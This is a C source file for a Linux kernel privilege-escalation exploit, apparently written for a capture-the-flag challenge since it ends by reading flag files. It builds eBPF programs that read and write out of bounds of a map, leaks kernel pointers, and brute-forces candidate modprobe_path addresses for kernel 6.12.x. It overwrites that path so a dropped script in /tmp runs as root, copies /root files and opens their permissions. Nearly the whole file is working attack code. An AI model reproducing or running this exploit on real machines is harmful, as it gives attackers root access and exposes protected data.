#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

void trigger_modprobe() {
    /* Create script that will be run as root */
    int fd = open("/tmp/x", O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd >= 0) {
        write(fd, "#!/bin/sh\nchmod 777 /root\ncp /root/* /tmp/ 2>/dev/null\nchmod 777 /tmp/*\n", 71);
        close(fd);
        chmod("/tmp/x", 0755);
    }

    /* Create trigger file with unknown magic */
    fd = open("/tmp/pwn", O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd >= 0) {
        write(fd, "\xff\xff\xff\xff", 4);
        close(fd);
        chmod("/tmp/pwn", 0755);
    }

    /* Execute to trigger modprobe_path */
    system("/tmp/pwn 2>/dev/null");
}

int main() {
    printf("=== eBPF Kernel Exploit ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] Map fd: %d\n", mfd);

    /* Leak kernel pointers */
    uint64_t heap_ptr = 0, ktext_ptr = 0;
    printf("[*] Scanning for pointers...\n");

    for (int64_t off = 0x100; off < 0x300; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 48) == 0xffff && heap_ptr == 0) {
            heap_ptr = v;
            printf("[+] Heap ptr at +0x%lx: 0x%lx\n", off, v);
        }
        if ((v >> 40) == 0xffffff && ktext_ptr == 0) {
            ktext_ptr = v;
            printf("[+] Kernel text ptr at +0x%lx: 0x%lx\n", off, v);
        }
    }

    if (!ktext_ptr) {
        printf("[-] No kernel text pointer found\n");
        return 1;
    }

    /* Calculate kernel base (KASLR slide) */
    /* Kernel functions are at kbase + known_offset */
    /* We need to identify the function and calculate base */

    /* For kernel 6.12.x, array_map_ops pointers include:
     * - array_map_alloc_check
     * - array_map_lookup_elem
     * etc.
     * These are at known offsets from kernel base */

    /* Let's try to find modprobe_path by calculating offset from base */
    /* Typical offsets for 6.12.x: 0x1c78d40 or similar */

    /* Strategy: We have heap OOB. To reach modprobe_path in .data, we need
     * to calculate the signed offset from our heap location to there.
     *
     * map_value is at some heap address H
     * modprobe_path is at kbase + MODPROBE_OFF
     *
     * offset = (kbase + MODPROBE_OFF) - H
     *
     * If H is around 0xffff9xxx... and kbase is 0xffffff8xxx...,
     * offset will be large but representable in int64_t.
     */

    /* From leaked pointers:
     * heap_ptr ~ 0xffff90cc8119bee0
     * ktext_ptr ~ 0xffffffff9ba3a25c
     *
     * The heap is at physmem+offset, typically around 0xffff888000000000
     * Kernel text is at 0xffffffff80000000 + kaslr_slide
     *
     * For ktext_ptr = 0xffffffff9ba3a25c:
     * Assuming this is some known function at offset ~0x1ba3a25c from kbase,
     * kbase might be around 0xffffffff80000000
     *
     * But that seems like a large offset. Let me reconsider...
     *
     * Actually, ktext_ptr could be at offset like 0x3a3a25c from kbase.
     * kbase = 0xffffffff9ba3a25c - 0x3a3a25c = 0xffffffff98000000
     * That doesn't look right either.
     *
     * Let me just try different modprobe offsets and see if any work.
     */

    printf("[*] Setting up modprobe trigger...\n");
    trigger_modprobe();

    /* Estimate our heap location from leaked nearby pointer */
    uint64_t our_approx_loc = heap_ptr & ~0xfffULL;  /* Align to page */

    printf("[*] Approximate map location: 0x%lx\n", our_approx_loc);

    /* Try different kernel base assumptions */
    uint64_t kbases[] = {
        ktext_ptr & 0xffffffffff000000ULL,
        (ktext_ptr & 0xffffff0000000000ULL) | 0xffffffff80000000ULL,
        0xffffffff80000000ULL + ((ktext_ptr >> 21) << 21),
    };

    uint64_t modprobe_offs[] = {
        0x1c78d40, 0x1c78d00, 0x1c78dc0, 0x1c78d60,
        0x1d78d40, 0x1e78d40, 0x1f78d40,
        0x1c50000, 0x1c60000, 0x1c70000, 0x1c80000,
    };

    for (int bi = 0; bi < sizeof(kbases)/sizeof(kbases[0]); bi++) {
        uint64_t kbase = kbases[bi];
        printf("\n[*] Trying kernel base: 0x%lx\n", kbase);

        for (int mi = 0; mi < sizeof(modprobe_offs)/sizeof(modprobe_offs[0]); mi++) {
            uint64_t modprobe_addr = kbase + modprobe_offs[mi];
            int64_t offset = (int64_t)(modprobe_addr - our_approx_loc);

            /* Read current value at that offset */
            uint64_t cur = arb_read(offset);

            /* Check if it looks like modprobe_path ("/sbin/modprobe" or similar) */
            char *c = (char*)&cur;
            if (c[0] == '/' && (c[1] == 's' || c[1] == 'b')) {
                printf("[+] Found potential modprobe_path at offset 0x%lx!\n", offset);
                printf("    Current value: 0x%lx \"%.8s\"\n", cur, c);

                /* Overwrite with "/tmp/x" */
                uint64_t payload = 0x0000782f706d742fULL;  /* "/tmp/x\0\0" */
                printf("[*] Writing \"/tmp/x\" to modprobe_path...\n");
                arb_write(offset, payload);

                /* Verify */
                cur = arb_read(offset);
                printf("[*] After write: 0x%lx \"%.8s\"\n", cur, (char*)&cur);

                /* Trigger */
                printf("[*] Triggering modprobe...\n");
                system("/tmp/pwn 2>/dev/null");
                sleep(1);

                /* Check for flag */
                system("cat /tmp/flag* 2>/dev/null");
                system("ls -la /tmp/");
                system("ls -la /root/ 2>/dev/null");
            }
        }
    }

    printf("\n[*] Final checks...\n");
    system("cat /tmp/flag* 2>/dev/null || echo 'No flag yet'");
    system("cat /root/flag 2>/dev/null || echo 'Cannot read /root/flag'");

    close(mfd);
    return 0;
}
